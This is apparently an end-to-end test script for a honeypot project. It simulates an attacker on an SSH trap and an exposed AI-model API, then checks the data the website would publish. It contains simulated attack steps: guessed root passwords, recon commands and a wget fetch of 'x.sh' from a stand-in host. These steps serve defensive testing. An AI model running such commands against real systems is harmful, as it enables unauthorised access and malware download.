#!/usr/bin/env bash
# Attacks both traps from a second, separate network and checks what the website would show.
# Only for a throwaway Linux machine (GitHub Actions): setup.sh replaces the firewall.
# Usage: sudo SKIP_GEO=1 ./server/setup.sh && sudo ./tests/end_to_end.sh
set -euo pipefail
ip netns del visitor 2>/dev/null || true
ip netns add visitor
ip link add trapside type veth peer name eth0 netns visitor
ip addr add 10.99.0.1/24 dev trapside && ip link set trapside up
ip -n visitor addr add 10.99.0.2/24 dev eth0 && ip -n visitor link set eth0 up
visit() { ip netns exec visitor "$@"; }
trapssh() { visit sshpass -p "$1" ssh -p 22 -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
  -o PubkeyAuthentication=no -o NumberOfPasswordPrompts=1 -o ConnectTimeout=10 root@10.99.0.1 "$2" </dev/null; }

echo "== Break into the Linux trap on port 22"
trapssh root 'id' && { echo "FAIL: the trap accepts the password root"; exit 1; } || true
trapssh hunter2 'uname -a; cat /proc/cpuinfo; wget http://198.51.100.7/x.sh' || true   # the download must fail

echo "== Use the AI trap on port 11434"
model=$(visit curl -fsS -m 10 http://10.99.0.1:11434/api/tags | python3 -c 'import json, sys; print(json.load(sys.stdin)["models"][0]["name"])')
visit curl -fsS -m 20 http://10.99.0.1:11434/api/generate \
  -d "{\"model\":\"$model\",\"prompt\":\"Say hi\",\"stream\":false}" | grep '"done"' | cut -c1-200

echo "== Every other port must stay closed"
for port in 2223 50022 8080; do
  visit curl -s -m 3 "http://10.99.0.1:$port" && { echo "FAIL: port $port answers"; exit 1; } || true
done

echo "== What the website would get"
sleep 3
systemctl start hackmap.service
python3 - <<'PY'
import json
text = open("/var/lib/hacktrap/data.json", encoding="utf-8").read()
data = json.loads(text)
print(json.dumps(data["totals"]), [v["what"] for v in data["recent"]])
traps = {v["trap"] for v in data["recent"] if v["level"] == "attack"}
assert traps == {"ssh", "ai"}, f"attacks were only seen on {traps}"
assert "10.99.0" not in text, "the public file contains an IP address"
assert "hunter2" not in text, "a password used by one address must stay private"
assert not data.get("test_data"), "real data must not be marked as test data"
PY
echo "End-to-end test passed."
